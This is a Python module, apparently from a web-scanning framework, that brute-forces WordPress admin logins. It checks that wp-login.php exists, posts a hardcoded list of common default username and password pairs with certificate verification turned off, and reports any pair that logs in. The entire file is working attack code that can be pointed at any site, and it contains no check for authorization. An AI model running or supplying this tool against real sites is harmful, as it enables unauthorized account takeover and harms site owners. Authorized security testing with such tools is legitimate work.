from __future__ import annotations

import requests
from typing import Dict, Any
from core.base_module import BaseModule, ModuleResult


class AdminBruteforce(BaseModule):
    """WordPress Admin Login Bruteforce."""
    
    module_id = "admin_bruteforce"
    name = "Admin Bruteforce"
    description = "Bruteforce WordPress admin login with common credentials"
    enabled_by_default = False
    config_key = "bruteforce_config"
    
    def run(self, target: str, context: Dict[str, Any]) -> ModuleResult:
        """Try common admin credentials."""
        
        if not target.startswith(('http://', 'https://')):
            target = f"https://{target}"
        target = target.rstrip('/')
        
        login_url = f"{target}/wp-login.php"
        
        # Common credentials to try
        common_creds = [
            ("admin", "admin"),
            ("admin", "password"),
            ("admin", "123456"),
            ("administrator", "admin"),
            ("administrator", "password"),
            ("wpadmin", "wpadmin"),
            ("root", "root"),
            ("test", "test"),
            ("user", "user"),
        ]
        
        results = {
            "target": target,
            "login_page_accessible": False,
            "credentials_found": None,
            "tried_credentials": len(common_creds)
        }
        
        session = requests.Session()
        session.verify = False
        
        try:
            # Check if login page exists
            resp = session.get(login_url, timeout=5)
            if resp.status_code != 200 or "wp-login" not in resp.text:
                results["error"] = "Login page not found or not WordPress"
                return ModuleResult(
                    module_id=self.module_id,
                    target=target,
                    ok=False,
                    status="skipped",
                    data=results
                )
            
            results["login_page_accessible"] = True
            
            # Try each credential
            for username, password in common_creds:
                login_data = {
                    'log': username,
                    'pwd': password,
                    'wp-submit': 'Log In',
                    'redirect_to': f'{target}/wp-admin/',
                    'testcookie': '1'
                }
                
                login_resp = session.post(login_url, data=login_data, timeout=10)
                
                # Check for successful login
                if "dashboard" in login_resp.text.lower() or "wp-admin" in login_resp.url:
                    results["credentials_found"] = f"{username}:{password}"
                    
                    return ModuleResult(
                        module_id=self.module_id,
                        target=target,
                        ok=True,
                        status="ok",
                        data=results
                    )
            
            # No credentials found
            results["error"] = "No valid credentials found"
            return ModuleResult(
                module_id=self.module_id,
                target=target,
                ok=False,
                status="skipped",
                data=results
            )
            
        except Exception as e:
            return ModuleResult(
                module_id=self.module_id,
                target=target,
                ok=False,
                status="error",
                error=str(e),
                data=results
            )
